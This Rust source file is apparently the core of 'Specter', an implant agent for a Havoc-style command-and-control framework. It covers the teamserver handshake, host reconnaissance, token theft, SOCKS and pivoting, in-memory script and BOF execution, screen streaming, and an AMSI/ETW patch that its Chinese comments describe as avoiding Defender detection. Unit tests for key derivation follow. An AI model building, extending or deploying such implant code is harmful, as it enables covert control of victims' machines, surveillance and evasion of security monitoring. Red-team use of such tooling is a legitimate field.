//! Core agent logic: init handshake and callback loop.

use red_cell_common::crypto::{
    AgentCryptoMaterial, derive_session_keys, derive_session_keys_for_version,
    generate_agent_crypto_material,
};
use tracing::{debug, info, warn};

use std::collections::HashMap;
use std::time::{Duration, Instant};

/// 热交互突发窗口（秒）：收到非空任务后的前 10 秒内降到 `HOT_INTERACTIVE_SLEEP_MS`，
/// 让交互终端与文件浏览响应接近实时。
pub(super) const HOT_INTERACTIVE_WINDOW: Duration = Duration::from_secs(10);
/// 热交互窗口内的极速回连间隔（毫秒）。
pub(super) const HOT_INTERACTIVE_SLEEP_MS: u64 = 80;
/// 交互式突发窗口（秒）：10~30 秒平滑回落到 `INTERACTIVE_SLEEP_MS`，30 秒后恢复基线休眠。
pub(super) const INTERACTIVE_BURST_WINDOW: Duration = Duration::from_secs(30);
/// 交互式温窗口内的回连间隔（毫秒）。
pub(super) const INTERACTIVE_SLEEP_MS: u64 = 300;
/// 文件上传或下载进行中的极速回连间隔（毫秒），消除大文件分块之间的空闲等待。
pub(super) const ACTIVE_TRANSFER_SLEEP_MS: u64 = 20;

use crate::metadata::{
    base_address, domain_name, hostname, is_elevated, local_ip, os_build, os_major, os_minor,
    os_service_pack, process_ppid, process_tid, username,
};

use crate::bypass::BypassEngine;
use crate::coffeeldr::{self, BofOutputQueue};
use crate::config::{AmsiEtwMode, SpecterConfig};
use crate::dispatch::{MemFileStore, PsScriptStore};
use crate::download::DownloadTracker;
use crate::ecdh::EcdhSession;
use crate::error::SpecterError;
use crate::job::JobStore;
use crate::pivot::PivotState;
use crate::protocol::{AgentMetadata, build_init_packet, parse_init_ack};
use crate::socket::SocketState;
use crate::token::TokenVault;
use crate::transport::FallbackTransport;

mod ecdh_loop;
pub(crate) mod kcp_channels;
pub(crate) mod kcp_push;
mod legacy_loop;
mod pivot_bridge;
mod screen_bridge;
mod screen_udp;
pub(crate) mod screen_udp_kcp;
mod session_recovery;
mod working_hours;

/// Running state of a Specter agent session.
#[derive(Debug)]
pub struct SpecterAgent {
    pub(super) agent_id: u32,
    raw_crypto: AgentCryptoMaterial,
    session_crypto: AgentCryptoMaterial,
    pub(super) config: SpecterConfig,
    pub(super) transport: FallbackTransport,
    /// Shared monotonic CTR block offset, mirroring the server's single offset.
    ///
    /// Both encrypt (send) and decrypt (recv) operations use and advance this
    /// single counter, matching the teamserver's `AgentEntry::ctr_block_offset`.
    ctr_offset: u64,
    /// Monotonic sequence counter for server-side replay protection.
    ///
    /// Prepended as 8 LE bytes to every callback payload before encryption.
    /// Starts at 1; the teamserver rejects any callback with seq ≤ last_seen_seq.
    callback_seq: u64,
    /// Token vault for impersonation/steal/make operations.
    pub(super) token_vault: TokenVault,
    /// Active file downloads being streamed back to the teamserver.
    pub(super) downloads: DownloadTracker,
    /// KCP 回调待发队列。
    ///
    /// 下载包优先走 KCP 2515；发送窗口不足时整条暂存在这里，等下一拍重试。
    /// 用独立队列而不是直接丢包，是因为下载数据必须按 WRITE / CLOSE 顺序到达。
    pub(super) kcp_push: kcp_push::KcpPushQueue,
    /// In-memory file staging area for `CommandMemFile` chunks.
    pub(super) mem_files: MemFileStore,
    /// Socket state for SOCKS5 proxy and reverse port forwarding.
    socket_state: SocketState,
    /// Pivot state for SMB pivot chain relay.
    pivot_state: PivotState,
    /// Job store for tracking background BOF threads and processes.
    pub(super) job_store: JobStore,
    /// Shared queue for callbacks produced by background BOF threads.
    pub(super) bof_output_queue: BofOutputQueue,
    /// In-memory PowerShell script store for `CommandPsImport`.
    pub(super) ps_scripts: PsScriptStore,
    /// 当前屏幕推流管道；None 表示未推流。
    ///
    /// 只在 Windows 构建存在：DXGI / Media Foundation 都是 Win32 COM 接口。
    #[cfg(windows)]
    pub(super) screen_stream: Option<crate::screen::ScreenStreamer>,
    /// 启动推流时收到的请求 ID，回填到每个 2590 回调头。
    ///
    /// 服务端不依赖该值，仅用于让同一次推流的帧在抓包里可以归组。
    #[cfg(windows)]
    pub(super) screen_request_id: u32,
    /// 连续推流失败次数；达到阈值自动停流，避免日志与 CPU 空转。
    #[cfg(windows)]
    pub(super) screen_error_streak: u32,
    /// 屏幕 UDP 发端通道；`None` 表示尚未启动推流或 UDP 建链失败（自动退回 2590 回调）。
    ///
    /// 生命周期由 `screen_bridge` 持有：2590 启动成功后创建，停止命令或推流管道销毁时置回 `None`。
    #[cfg(windows)]
    pub(in crate::agent) screen_udp: Option<screen_udp::ScreenUdpTransport>,
    /// 屏幕 UDP 独立推流线程句柄；`Some` 表示已由专用 OS 线程接管采集/编码/UDP 收发。
    ///
    /// 脱离主循环后，HTTP `checkin`/`get_job`、终端命令和文件下载不再打断 60/90 fps 节拍。
    #[cfg(windows)]
    pub(in crate::agent) screen_worker: Option<screen_bridge::ScreenWorkerHandle>,
    /// 2590 命令显式下发的目标帧率（1..=120）；`None` 时走环境变量或默认值。
    #[cfg(windows)]
    pub(super) screen_target_fps: Option<u32>,
    /// 2590 命令显式下发的最大输出高度（像素，如 1080/720）；`None` 表示原生分辨率。
    #[cfg(windows)]
    pub(super) screen_max_height: Option<u32>,
    /// 2590 命令显式下发的显示器下标（0=主屏，1..N=副屏）。
    #[cfg(windows)]
    pub(super) screen_monitor_index: u8,
    /// Active ECDH session when `listener_pub_key` is set in config.
    ///
    /// When `Some`, all post-registration traffic uses AES-256-GCM session
    /// packets instead of the legacy Demon AES-CTR wire format.
    pub(super) ecdh_session: Option<EcdhSession>,
    /// 最近一次收到非空业务任务的单调时钟时刻；用于 30 秒交互式自适应加速。
    pub(super) last_task_at: Option<Instant>,
}

impl SpecterAgent {
    /// Create a new agent with a random ID and fresh crypto material.
    pub fn new(config: SpecterConfig) -> Result<Self, SpecterError> {
        config.validate()?;

        let agent_id = rand::random::<u32>() | 1; // ensure non-zero
        let raw_crypto = generate_agent_crypto_material()?;
        let session_crypto = match config.init_secret.as_deref() {
            None => raw_crypto.clone(),
            Some(secret) => {
                if let Some(version) = config.init_secret_version {
                    derive_session_keys_for_version(
                        &raw_crypto.key,
                        &raw_crypto.iv,
                        version,
                        &[(version, secret.as_bytes())],
                    )?
                } else {
                    derive_session_keys(&raw_crypto.key, &raw_crypto.iv, secret.as_bytes())?
                }
            }
        };
        let transport = FallbackTransport::new(&config)?;

        info!(
            agent_id = format_args!("0x{agent_id:08X}"),
            hkdf_session = config.init_secret.is_some(),
            "agent initialized"
        );

        Ok(Self {
            agent_id,
            raw_crypto,
            session_crypto,
            config,
            transport,
            ctr_offset: 0,
            callback_seq: 1,
            token_vault: TokenVault::new(),
            downloads: DownloadTracker::new(),
            kcp_push: kcp_push::KcpPushQueue::new(),
            mem_files: HashMap::new(),
            socket_state: SocketState::new(),
            pivot_state: PivotState::new(),
            job_store: JobStore::new(),
            bof_output_queue: coffeeldr::new_bof_output_queue(),
            ps_scripts: PsScriptStore::new(),
            #[cfg(windows)]
            screen_stream: None,
            #[cfg(windows)]
            screen_request_id: 0,
            #[cfg(windows)]
            screen_error_streak: 0,
            #[cfg(windows)]
            screen_udp: None,
            #[cfg(windows)]
            screen_worker: None,
            #[cfg(windows)]
            screen_target_fps: None,
            #[cfg(windows)]
            screen_max_height: None,
            #[cfg(windows)]
            screen_monitor_index: 0,
            ecdh_session: None,
            last_task_at: None,
        })
    }

    /// 注册成功后按配置应用 AMSI / ETW 绕过。
    ///
    /// 时机与 Archon 对齐：先完成首次注册，再改宿主进程的 `AmsiScanBuffer` /
    /// `NtTraceEvent`。启动即加载 `amsi.dll` 更容易被 Defender 注意到。
    /// 补丁失败只记录警告，不中断主循环——绕过是增强项，不该让植入体失联。
    fn apply_amsi_etw_bypass(&self) {
        match self.config.amsi_etw_mode {
            // 操作员显式关闭，或 profile 没配：不动宿主进程。
            AmsiEtwMode::None => {}
            AmsiEtwMode::Patch => {
                // BypassEngine 只保存“原始字节”用于将来 restore；drop 本身不会
                // 撤销补丁，因此进程级补丁在整个 agent 生命周期内持续生效。
                let mut engine = BypassEngine::new();
                match engine.apply() {
                    Ok(count) => info!(count, "AMSI/ETW 内存补丁已应用"),
                    Err(error) => warn!(%error, "AMSI/ETW 内存补丁失败，agent 继续运行"),
                }
            }
            // 硬件断点是线程级方案：不能在启动线程上打点，否则只影响主循环。
            // 真正的安装发生在每次 execute-assembly 的工作线程（dotnet 模块）。
            AmsiEtwMode::Hwbp => {
                info!("AMSI/ETW 硬件断点模式：将在每次 execute-assembly 时按线程安装");
            }
        }
    }

    /// Collect metadata about the current host environment.
    pub fn collect_metadata(&self) -> AgentMetadata {
        AgentMetadata {
            hostname: hostname(),
            username: username(),
            domain_name: domain_name(),
            internal_ip: local_ip(),
            process_path: std::env::current_exe()
                .map(|p| p.display().to_string())
                .unwrap_or_default(),
            process_pid: std::process::id(),
            process_tid: process_tid(),
            process_ppid: process_ppid(),
            process_arch: if cfg!(target_arch = "x86_64") { 2 } else { 1 },
            elevated: is_elevated(),
            base_address: base_address(),
            os_major: os_major(),
            os_minor: os_minor(),
            os_product_type: 1,
            os_service_pack: u32::from(os_service_pack()),
            os_build: os_build(),
            os_arch: if cfg!(target_arch = "x86_64") { 9 } else { 0 },
            sleep_delay: (self.config.sleep_delay_ms + 500) / 1000,
            sleep_jitter: self.config.sleep_jitter,
            kill_date: self.config.kill_date.map_or(0, |kd| kd as u64),
            working_hours: self.config.working_hours.unwrap_or(0),
        }
    }

    /// Perform the DEMON_INIT handshake with the teamserver.
    ///
    /// Sends the init packet and validates the acknowledgement. On success,
    /// the local CTR state is synchronised with the shared teamserver offset.
    pub async fn init_handshake(&mut self) -> Result<(), SpecterError> {
        let metadata = self.collect_metadata();
        let packet = build_init_packet(
            self.agent_id,
            &self.raw_crypto,
            &metadata,
            self.config.init_secret_version,
        )?;

        info!(agent_id = format_args!("0x{:08X}", self.agent_id), "sending DEMON_INIT");

        let response = self.transport.send(&packet).await?;
        let ack_blocks = parse_init_ack(&response, self.agent_id, &self.session_crypto)?;

        // The init ACK consumes CTR blocks on the shared offset (server advances
        // the same counter when it encrypts the ACK).
        self.ctr_offset += ack_blocks;

        info!(
            agent_id = format_args!("0x{:08X}", self.agent_id),
            ctr_offset = self.ctr_offset,
            "DEMON_INIT handshake complete (monotonic CTR)"
        );

        Ok(())
    }

    /// 尝试用 KCP 把待发队列排空；返回停止原因。
    ///
    /// 下载回调每轮先调用一次：上一拍因窗口不足留下的包必须比新生成的数据
    /// 更早发出，否则 core 会先收到 CLOSE 再收到 WRITE，文件直接残缺。
    ///
    /// 返回 [`DrainStop::NoSession`] 时，调用方必须把队列里剩下的条目按序
    /// 改走加密 HTTP 回落——此时新数据已经发不了 KCP，旧条目若还留在队列里
    /// 等重连，就会排到新数据后面落地，同样让 core 收到错位的文件内容。
    ///
    /// screen_udp 只在 Windows 构建存在；非 Windows 上队列永远为空，
    /// 直接返回 [`DrainStop::Drained`]，调用方无需区分平台。
    pub(super) fn flush_kcp_push(&mut self) -> kcp_push::DrainStop {
        // 排空前后的积压条数只为排障：能看出「为什么这一轮还在堵」。
        let queued_before = self.kcp_push.len();
        #[cfg(windows)]
        {
            // 优先走独立推流线程持有的共享 KCP 会话，其次走内联 `screen_udp`。
            let stop = if let Some(worker) = self.screen_worker.as_ref().filter(|w| w.is_alive()) {
                self.kcp_push.drain(|channel, request_id, payload| {
                    worker.send_kcp_channel(channel, request_id, payload)
                })
            } else if let Some(udp) = self.screen_udp.as_mut() {
                self.kcp_push.drain(|channel, request_id, payload| {
                    udp.send_kcp_channel(channel, request_id, payload)
                })
            } else if self.kcp_push.is_empty() {
                kcp_push::DrainStop::Drained
            } else {
                kcp_push::DrainStop::NoSession
            };
            if stop != kcp_push::DrainStop::Drained || queued_before > 0 {
                debug!(
                    queued_before,
                    queued_after = self.kcp_push.len(),
                    ?stop,
                    "KCP 待发回调排空结果"
                );
            }
            stop
        }
        #[cfg(not(windows))]
        {
            // 非 Windows 没有屏幕 UDP，正常不会有包入队；非空只可能是接线错了。
            if queued_before > 0 {
                debug!(queued = queued_before, "非 Windows 构建出现 KCP 待发回调，队列不会排空");
            }
            kcp_push::DrainStop::Drained
        }
    }

    /// 记录一次非空业务任务到达，开启或刷新 30 秒交互式快速心跳窗口。
    pub(super) fn mark_interactive_activity(&mut self) {
        self.last_task_at = Some(Instant::now());
    }

    /// 计算当前应生效的交互/传输加速睡眠上限（毫秒）；空闲时返回 `None` 走配置基线。
    ///
    /// 三档平滑回落：
    /// 1. 有活跃文件上传（`mem_files` 非空）或下载（`downloads` 非空）→ 20 ms；
    /// 2. 收到真实任务 10 秒内（热交互）→ 80 ms；
    /// 3. 收到真实任务 10~30 秒内（温交互）→ 300 ms。
    pub(super) fn adaptive_sleep_cap_ms(&self) -> Option<u64> {
        if !self.downloads.is_empty() || !self.mem_files.is_empty() {
            return Some(ACTIVE_TRANSFER_SLEEP_MS);
        }
        let elapsed = self.last_task_at?.elapsed();
        if elapsed < HOT_INTERACTIVE_WINDOW {
            Some(HOT_INTERACTIVE_SLEEP_MS)
        } else if elapsed < INTERACTIVE_BURST_WINDOW {
            Some(INTERACTIVE_SLEEP_MS)
        } else {
            None
        }
    }

    /// Return the agent ID.
    #[must_use]
    pub fn agent_id(&self) -> u32 {
        self.agent_id
    }

    /// Return the current shared CTR block offset.
    #[must_use]
    pub fn ctr_offset(&self) -> u64 {
        self.ctr_offset
    }

    /// Return the next sequence number that will be used in the next callback packet.
    #[must_use]
    pub fn callback_seq(&self) -> u64 {
        self.callback_seq
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn agent_creation_succeeds() {
        let config = SpecterConfig::default();
        let agent = SpecterAgent::new(config);
        assert!(agent.is_ok());
        let agent = agent.expect("already checked");
        assert_ne!(agent.agent_id(), 0);
    }

    #[test]
    fn agent_without_init_secret_uses_raw_session_crypto() {
        let agent = SpecterAgent::new(SpecterConfig::default()).expect("agent creation");
        assert_eq!(agent.raw_crypto, agent.session_crypto);
    }

    #[test]
    fn agent_with_init_secret_derives_session_crypto() {
        let config = SpecterConfig {
            init_secret: Some(String::from("shared-init-secret")),
            ..Default::default()
        };
        let agent = SpecterAgent::new(config).expect("agent creation");

        assert_ne!(agent.raw_crypto, agent.session_crypto);
    }

    #[test]
    fn derive_session_keys_matches_external_hkdf_reference_vectors() {
        // Generated independently with Python's `cryptography` HKDF(SHA256).
        let agent_key = [
            0x00, 0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88, 0x99, 0xaa, 0xbb, 0xcc, 0xdd,
            0xee, 0xff, 0xfe, 0xdc, 0xba, 0x98, 0x76, 0x54, 0x32, 0x10, 0x01, 0x23, 0x45, 0x67,
            0x89, 0xab, 0xcd, 0xef,
        ];
        let agent_iv = [
            0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88, 0x99, 0xaa, 0xbb, 0xcc, 0xdd, 0xee,
            0xff, 0x00,
        ];

        let alpha = derive_session_keys(&agent_key, &agent_iv, b"server-secret-alpha")
            .expect("alpha derivation");
        assert_eq!(
            alpha.key,
            [
                0x14, 0x9f, 0x14, 0xa0, 0xb5, 0xfc, 0xc3, 0xe1, 0x91, 0x2e, 0xf7, 0x33, 0x2b, 0x29,
                0x69, 0x58, 0x00, 0x2c, 0xaa, 0x64, 0x2a, 0xe2, 0xe5, 0x97, 0xcf, 0xc8, 0xcc, 0xb2,
                0x42, 0xa0, 0xcd, 0x84,
            ]
        );
        assert_eq!(
            alpha.iv,
            [
                0xff, 0x70, 0x00, 0x60, 0x9d, 0x52, 0x44, 0xb5, 0xbc, 0x8b, 0x82, 0xb9, 0x57, 0xaa,
                0x34, 0x48,
            ]
        );

        let bravo = derive_session_keys(&agent_key, &agent_iv, b"server-secret-bravo")
            .expect("bravo derivation");
        assert_eq!(
            bravo.key,
            [
                0x02, 0x83, 0xe9, 0x7f, 0x94, 0xbe, 0x88, 0x63, 0x4b, 0xef, 0xf0, 0x00, 0xab, 0x56,
                0x7b, 0xc6, 0xb0, 0xf9, 0x81, 0x1e, 0xfc, 0x8d, 0xda, 0xf4, 0x65, 0x6c, 0x65, 0xd4,
                0x8f, 0x56, 0xc3, 0x92,
            ]
        );
        assert_eq!(
            bravo.iv,
            [
                0x40, 0xcc, 0x14, 0x69, 0x4b, 0xc5, 0xf0, 0x10, 0xc9, 0x56, 0x79, 0x7a, 0xc1, 0x03,
                0x3b, 0xc2,
            ]
        );
    }

    #[test]
    fn agent_metadata_has_correct_arch_on_x86_64() {
        let config = SpecterConfig::default();
        let agent = SpecterAgent::new(config).expect("agent");
        let meta = agent.collect_metadata();
        if cfg!(target_arch = "x86_64") {
            assert_eq!(meta.process_arch, 2);
            assert_eq!(meta.os_arch, 9);
        }
    }

    #[test]
    fn collect_metadata_converts_sleep_delay_ms_to_seconds() {
        let config = SpecterConfig { sleep_delay_ms: 10_000, ..Default::default() };
        let agent = SpecterAgent::new(config).expect("agent creation");
        let metadata = agent.collect_metadata();
        assert_eq!(metadata.sleep_delay, 10, "10000 ms should be reported as 10 seconds");
    }

    #[test]
    fn collect_metadata_rounds_sub_second_sleep_delay_to_nearest() {
        let config_500 = SpecterConfig { sleep_delay_ms: 500, ..Default::default() };
        let agent_500 = SpecterAgent::new(config_500).expect("agent creation");
        assert_eq!(agent_500.collect_metadata().sleep_delay, 1, "500 ms should round to 1 s");

        let config_499 = SpecterConfig { sleep_delay_ms: 499, ..Default::default() };
        let agent_499 = SpecterAgent::new(config_499).expect("agent creation");
        assert_eq!(agent_499.collect_metadata().sleep_delay, 0, "499 ms should round to 0 s");

        let config_1499 = SpecterConfig { sleep_delay_ms: 1_499, ..Default::default() };
        let agent_1499 = SpecterAgent::new(config_1499).expect("agent creation");
        assert_eq!(agent_1499.collect_metadata().sleep_delay, 1, "1499 ms should round to 1 s");

        let config_1500 = SpecterConfig { sleep_delay_ms: 1_500, ..Default::default() };
        let agent_1500 = SpecterAgent::new(config_1500).expect("agent creation");
        assert_eq!(agent_1500.collect_metadata().sleep_delay, 2, "1500 ms should round to 2 s");
    }

    #[test]
    fn collect_metadata_includes_kill_date_from_config() {
        let config = SpecterConfig { kill_date: Some(1_893_456_000), ..Default::default() };
        let agent = SpecterAgent::new(config).expect("agent creation");
        let metadata = agent.collect_metadata();
        assert_eq!(metadata.kill_date, 1_893_456_000);
    }

    #[test]
    fn collect_metadata_includes_working_hours_from_config() {
        let wh = ((1_u32 << 22)
            | ((9_u32 & 0b01_1111) << 17)
            | ((0_u32 & 0b11_1111) << 11)
            | ((17_u32 & 0b01_1111) << 6)
            | (0_u32 & 0b11_1111)) as i32;
        let config = SpecterConfig { working_hours: Some(wh), ..Default::default() };
        let agent = SpecterAgent::new(config).expect("agent creation");
        let metadata = agent.collect_metadata();
        assert_eq!(metadata.working_hours, wh);
    }

    #[test]
    fn ctr_accessor_reflects_current_offset() {
        let mut agent = SpecterAgent::new(SpecterConfig::default()).expect("agent");
        agent.ctr_offset = 7;

        assert_eq!(agent.ctr_offset(), 7);
    }

    #[test]
    fn callback_seq_starts_at_one() {
        let agent = SpecterAgent::new(SpecterConfig::default()).expect("agent");
        assert_eq!(agent.callback_seq(), 1);
    }
}
